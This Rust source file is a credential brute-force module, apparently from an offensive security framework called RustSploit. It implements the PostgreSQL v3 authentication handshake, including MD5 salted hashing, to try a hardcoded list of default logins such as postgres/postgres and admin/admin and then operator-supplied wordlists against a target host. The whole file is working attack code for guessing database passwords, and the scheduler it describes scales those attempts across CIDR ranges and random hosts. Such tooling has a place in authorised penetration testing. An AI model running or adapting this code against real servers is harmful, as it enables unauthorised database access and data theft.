//! PostgreSQL credential brute-force.
//!
//! Single-target probe — the scheduler handles CIDR / random / file / multi
//! fan-out. Each invocation tries default credentials first, then iterates
//! over operator-supplied wordlists via `crate::utils::creds_helper`.

use crate::module::{ModuleCtx, ModuleOutcome};
use anyhow::Result;
use std::time::Duration;

use crate::module_info::{ModuleInfo, ModuleRank};
use crate::utils::LoginResult;
use crate::utils::creds_helper::{self, CredsRun};

const DEFAULT_PG_PORT: u16 = 5432;

/// Common defaults — covers Docker images, dev installs, IoT appliances.
const DEFAULT_PG_CREDS: &[(&str, &str)] = &[
    ("postgres", "postgres"),
    ("postgres", ""),
    ("postgres", "password"),
    ("postgres", "admin"),
    ("postgres", "root"),
    ("admin", "admin"),
    ("admin", "password"),
    ("root", "root"),
];

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "PostgreSQL Bruteforce".to_string(),
        description:
            "Tests PostgreSQL authentication via the protocol v3 startup flow. Cleartext (R 3) \
             and MD5 (R 5) auth methods supported; SASL/GSS/SSPI fall through as unsupported. \
             Tries common defaults first, then operator-supplied wordlists. Single-target — \
             scheduler does CIDR / random / file fan-out."
                .to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec!["https://www.postgresql.org/docs/current/protocol-flow.html".to_string()],
        disclosure_date: None,
        rank: ModuleRank::Normal,
        default_port: Some(5432),
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    creds_helper::run(
        ctx,
        CredsRun {
            service_name: "postgres",
            default_port: DEFAULT_PG_PORT,
            source_module: "creds/generic/postgres_bruteforce",
            defaults: DEFAULT_PG_CREDS,
            password_only: false,
            skip_precheck: false,
        },
        |host: String, port: u16, user: String, pass: String, timeout: std::time::Duration| async move {
            probe(&host, port, &user, &pass, timeout).await
        },
    )
    .await
}

/// One PostgreSQL auth attempt. Sends the v3 startup-message with the
/// supplied user, then either Password / Md5 response on demand.
/// Returns Success on `AuthenticationOk` (R 0), AuthFailed on
/// `ErrorResponse` (E), retryable Error on connection issues.
async fn probe(host: &str, port: u16, user: &str, pass: &str, timeout: Duration) -> LoginResult {
    use tokio::io::AsyncWriteExt;

    let addr = crate::utils::network::format_host_port(host, port);
    let mut stream = match crate::utils::creds_helper::connect_with_timeout(&addr, timeout).await {
        Ok(s) => s,
        Err(e) => {
            return LoginResult::Error {
                message: format!("connect: {e}"),
                retryable: true,
            };
        }
    };

    let mut params = Vec::<u8>::new();
    params.extend_from_slice(b"user\0");
    params.extend_from_slice(user.as_bytes());
    params.push(0);
    params.extend_from_slice(b"database\0");
    // Connect to the conventional "postgres" maintenance DB, NOT a DB named after
    // the user. `database=user` made a valid superuser whose own DB doesn't exist
    // fail startup with ErrorResponse 3D000 (database does not exist), which we
    // read as a login failure — a false negative on otherwise-correct credentials.
    params.extend_from_slice(b"postgres");
    params.push(0);
    params.push(0); // trailing null

    let total_len: u32 = 4 + 4 + u32::try_from(params.len()).unwrap_or(u32::MAX);
    let mut msg = Vec::with_capacity(usize::try_from(total_len).unwrap_or(usize::MAX));
    msg.extend_from_slice(&total_len.to_be_bytes());
    msg.extend_from_slice(&196608u32.to_be_bytes()); // protocol 3.0
    msg.extend_from_slice(&params);

    if let Err(e) = stream.write_all(&msg).await {
        return LoginResult::Error {
            message: format!("write startup: {e}"),
            retryable: true,
        };
    }

    let mut header = [0u8; 5];
    // Overall deadline for the whole auth exchange: each individual read has
    // its own timeout, but a server streaming ParameterStatus/notice
    // messages forever would otherwise keep a single attempt alive forever.
    // Bound both wall-clock (the attempt timeout) and message count.
    let deadline = std::time::Instant::now() + timeout;
    let mut messages_seen = 0usize;
    loop {
        messages_seen += 1;
        if messages_seen > 64 {
            return LoginResult::Error {
                message: "too many protocol messages during auth".to_string(),
                retryable: false,
            };
        }
        let remaining = match deadline.checked_duration_since(std::time::Instant::now()) {
            Some(r) if !r.is_zero() => r,
            _ => {
                return LoginResult::Error {
                    message: "overall postgres auth deadline exceeded".to_string(),
                    retryable: true,
                };
            }
        };
        if let Err(e) =
            crate::utils::creds_helper::read_exact_with_timeout(&mut stream, &mut header, remaining)
                .await
        {
            return LoginResult::Error {
                message: format!("read header: {e}"),
                retryable: true,
            };
        }
        let [msg_type, m0, m1, m2, m3] = header;
        let msg_len = u32::from_be_bytes([m0, m1, m2, m3]);
        if !(5..=64 * 1024).contains(&msg_len) {
            return LoginResult::Error {
                message: format!("invalid message length {msg_len}"),
                retryable: false,
            };
        }
        let body_len = usize::try_from(msg_len - 4).unwrap_or(usize::MAX);
        let mut body = vec![0u8; body_len];
        let remaining = match deadline.checked_duration_since(std::time::Instant::now()) {
            Some(r) if !r.is_zero() => r,
            _ => {
                return LoginResult::Error {
                    message: "overall postgres auth deadline exceeded".to_string(),
                    retryable: true,
                };
            }
        };
        if body_len > 0
            && let Err(e) = crate::utils::creds_helper::read_exact_with_timeout(
                &mut stream,
                &mut body,
                remaining,
            )
            .await
        {
            return LoginResult::Error {
                message: format!("read body: {e}"),
                retryable: true,
            };
        }
        match msg_type {
            b'R' => {
                let auth_type = match body.get(..4).and_then(|s| <[u8; 4]>::try_from(s).ok()) {
                    Some(bytes) => u32::from_be_bytes(bytes),
                    None => {
                        return LoginResult::Error {
                            message: "short auth msg".to_string(),
                            retryable: false,
                        };
                    }
                };
                match auth_type {
                    0 => return LoginResult::Success,
                    3 => {
                        let mut pw_msg = Vec::new();
                        pw_msg.push(b'p');
                        let plen = u32::try_from(4 + pass.len() + 1).unwrap_or(u32::MAX);
                        pw_msg.extend_from_slice(&plen.to_be_bytes());
                        pw_msg.extend_from_slice(pass.as_bytes());
                        pw_msg.push(0);
                        if let Err(e) = stream.write_all(&pw_msg).await {
                            return LoginResult::Error {
                                message: format!("write pw: {e}"),
                                retryable: true,
                            };
                        }
                    }
                    5 => {
                        let salt: &[u8] = match body.get(4..8) {
                            Some(s) => s,
                            None => {
                                return LoginResult::Error {
                                    message: "short md5 salt".to_string(),
                                    retryable: false,
                                };
                            }
                        };
                        let inner =
                            format!("{:x}", md5::compute(format!("{}{}", pass, user).as_bytes()));
                        let mut hash_input = Vec::with_capacity(inner.len() + 4);
                        hash_input.extend_from_slice(inner.as_bytes());
                        hash_input.extend_from_slice(salt);
                        let outer = format!("md5{:x}", md5::compute(&hash_input));
                        let mut pw_msg = Vec::new();
                        pw_msg.push(b'p');
                        let plen = u32::try_from(4 + outer.len() + 1).unwrap_or(u32::MAX);
                        pw_msg.extend_from_slice(&plen.to_be_bytes());
                        pw_msg.extend_from_slice(outer.as_bytes());
                        pw_msg.push(0);
                        if let Err(e) = stream.write_all(&pw_msg).await {
                            return LoginResult::Error {
                                message: format!("write md5: {e}"),
                                retryable: true,
                            };
                        }
                    }
                    other => {
                        return LoginResult::Error {
                            message: format!("unsupported auth method {other}"),
                            retryable: false,
                        };
                    }
                }
            }
            b'E' => return LoginResult::AuthFailed,
            _ => continue,
        }
    }
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/postgres_bruteforce",
    native
);
